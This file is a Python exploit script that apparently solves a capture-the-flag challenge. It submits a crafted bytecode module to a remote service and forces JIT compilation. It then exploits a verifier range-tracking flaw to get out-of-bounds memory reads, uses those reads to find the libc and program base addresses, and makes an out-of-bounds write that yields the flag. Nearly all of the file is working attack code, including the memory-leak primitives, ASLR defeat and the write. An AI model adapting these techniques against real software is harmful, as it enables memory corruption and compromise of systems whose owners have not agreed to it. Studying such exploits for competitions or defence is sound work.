#!/usr/bin/env python3
import re
import struct
import sys
from pwn import remote, context

context.log_level = "error"

MASK = (1 << 64) - 1


def fnv1a(data: bytes) -> int:
    h = 0x811C9DC5
    for x in data:
        h ^= x
        h = (h * 0x01000193) & 0xFFFFFFFF
        h ^= h >> 13
    return h


def build_module(insts, blocks) -> bytes:
    body = b"".join(struct.pack("<HHHH", *b) for b in blocks) + b"".join(insts)
    header = struct.pack(
        "<QQ",
        0x34475854 | (4 << 32) | (len(blocks) << 48),
        len(insts) | (fnv1a(body) << 32),
    )
    return header + body


def i11(r): return bytes([0x11, r]) + b"\0" * 14
def i12(r): return bytes([0x12, r]) + b"\0" * 14
def i20(r, imm): return bytes([0x20, r]) + b"\0" * 6 + struct.pack("<Q", imm)
def i30(d, a, b): return bytes([0x30, d, a, b]) + b"\0" * 12
def i40(r): return bytes([0x40, 0, r]) + b"\0" * 13
def i41(d, idx): return bytes([0x41, d, idx]) + b"\0" * 13
def i42(idx, val): return bytes([0x42, 0, idx, val]) + b"\0" * 12
def i51(a, b): return bytes([0x51, 0, a, b]) + b"\0" * 12
def i60(): return bytes([0x60]) + b"\0" * 15
def i70(r): return bytes([0x70, 0, r]) + b"\0" * 13
def i71(): return bytes([0x71]) + b"\0" * 15
def i7f(r): return bytes([0x7f, 0, r]) + b"\0" * 13


def build_exploit_module():
    insts = [
        # block0: setup registers and always take the non-asserting branch
        i11(1), i12(2), i20(3, 0x2A), i30(4, 1, 3),
        i20(5, 0x0033000434544750), i20(6, 0x0000000100000102),
        i20(0, 1), i70(0),
        # block1: verifier-reachable, runtime-skipped; 0x40 poisons the range mask
        i40(1), i40(4), i51(1, 4), i71(),
        # block2: runtime path of the first diamond
        i71(),
        # block3: mode switch, arg2=0 -> leak, arg2=1 -> write
        i70(2),
        # block4: leak path
        i41(7, 1), i7f(7),
        # block5: exploit path
        i42(1, 5), i42(4, 6), i60(), i7f(2),
    ]
    blocks = [
        (0, 8, 1, 2),
        (8, 4, 3, 0xFFFF),
        (12, 1, 3, 0xFFFF),
        (13, 1, 4, 5),
        (14, 2, 0xFFFF, 0xFFFF),
        (16, 4, 0xFFFF, 0xFFFF),
    ]
    return build_module(insts, blocks)


def run_idx(io, arg1, arg2=0):
    io.sendline(f"run 0x{arg1 & MASK:x} 0x{arg2 & MASK:x}".encode())
    out = io.recvuntil(b"gate> ", timeout=5)
    m = re.search(rb"result=([0-9a-f]+)", out)
    return (int(m.group(1), 16) if m else None), out


def main():
    if len(sys.argv) < 2:
        raise SystemExit("usage: python exp.py <host> [port]")
    host = sys.argv[1]
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 9999
    mod = build_exploit_module()
    io = remote(host, port, ssl=True)
    io.recvuntil(b"gate> ", timeout=5)

    io.sendline(b"submit " + mod.hex().encode())
    out = io.recvuntil(b"gate> ", timeout=5)
    assert b"module accepted" in out, out

    # 12 successful base-tier runs trigger JIT compilation.
    for _ in range(12):
        io.sendline(b"run 0 0")
        out = io.recvuntil(b"gate> ", timeout=5)
        assert b"result=" in out, out

    io.sendline(b"status")
    out = io.recvuntil(b"gate> ", timeout=5)
    assert b"tier=native" in out, out

    # The child's 0x1000 mmap base is mem_base = m + O2, O2 = 0xe8 + 8*k.
    vals = [run_idx(io, 8 - (0xE8 + 8 * k), 0)[0] for k in range(47)]
    kzero = next((k for k in range(47) if all(x == 0 for x in vals[k:])), None)
    assert kzero is not None
    K = kzero - 2
    O2 = 0xE8 + 8 * K
    stub = run_idx(io, -16 * 0x1000 + 8 - O2, 0)[0]
    assert stub == 0x48000000A0EC8148, "wrong O2"
    print(f"[+] O2 = {O2:#x}, JIT stub verified")

    # Parse the in-memory ELF of libc at m+0x4000.
    BASE = 0x4000

    def R(off):
        return run_idx(io, BASE + off - O2, 0)[0]

    hdr = [R(i) for i in (0, 8, 0x10, 0x18, 0x20, 0x28, 0x30, 0x38)]
    phoff = hdr[4]
    e_phentsize = (hdr[6] >> 48) & 0xFFFF
    e_phnum = hdr[7] & 0xFFFF

    dyn_vaddr = None
    for i in range(e_phnum):
        a = phoff + i * e_phentsize
        q0 = R(a)
        va = R(a + 0x10)
        if q0 & 0xFFFFFFFF == 2:
            dyn_vaddr = va
    assert dyn_vaddr is not None

    tags = {}
    for i in range(0, 0x1D0, 16):
        tag = R(dyn_vaddr + i)
        val = R(dyn_vaddr + i + 8)
        tags[tag] = val
        if tag == 0:
            break

    strtab_abs = tags[5]
    soname_off = tags[14]

    low = strtab_abs & 0xFFF
    dynstr_vaddr = None
    for i in range(0x28):
        v = low + i * 0x1000
        q = R(v + soname_off)
        if q is not None and q.to_bytes(8, "little").startswith(b"libc.so."):
            dynstr_vaddr = v
            break
    assert dynstr_vaddr is not None

    libc_base = (strtab_abs - dynstr_vaddr) & MASK
    m_abs = (libc_base - BASE) & MASK
    mem_abs = (m_abs + O2) & MASK
    print(f"[+] libc base = {libc_base:#x}, mem_base = {mem_abs:#x}")

    # block1's unused 0x51 makes the JIT embed PIE+0x1840 at code+0xb7.
    helper = run_idx(io, 0xB7 - 0x10000 - O2, 0)[0]
    assert helper is not None and ((helper - 0x1840) & 0xFFF) == 0
    pie_base = (helper - 0x1840) & MASK
    elfq = run_idx(io, pie_base - mem_abs, 0)[0]
    assert elfq in (0x03010102464C457F, 0x00010102464C457F)
    print(f"[+] PIE base = {pie_base:#x}")

    shared = run_idx(io, pie_base + 0x6BB0 - mem_abs, 0)[0]
    assert shared is not None and (shared & 0xFFF) == 0
    magic = run_idx(io, shared + 8 - mem_abs, 0)[0]
    assert magic == 0x002E000434544750
    print(f"[+] shared packet = {shared:#x}")

    # Final run: block5 writes the two qwords that append the duplicate op2 record.
    base_index = shared + 8 - mem_abs
    _, out = run_idx(io, base_index, 1)
    print(out.decode("latin1", errors="replace"))
    m = re.search(rb"gate=([0-9a-f]{8,})", out)
    if not m:
        print("[-] failed: no gate hex")
        sys.exit(1)
    flag = bytes.fromhex(m.group(1).decode()).decode("latin1", errors="replace").strip()
    print(f"[+] FLAG: {flag}")
    io.close()


if __name__ == "__main__":
    main()
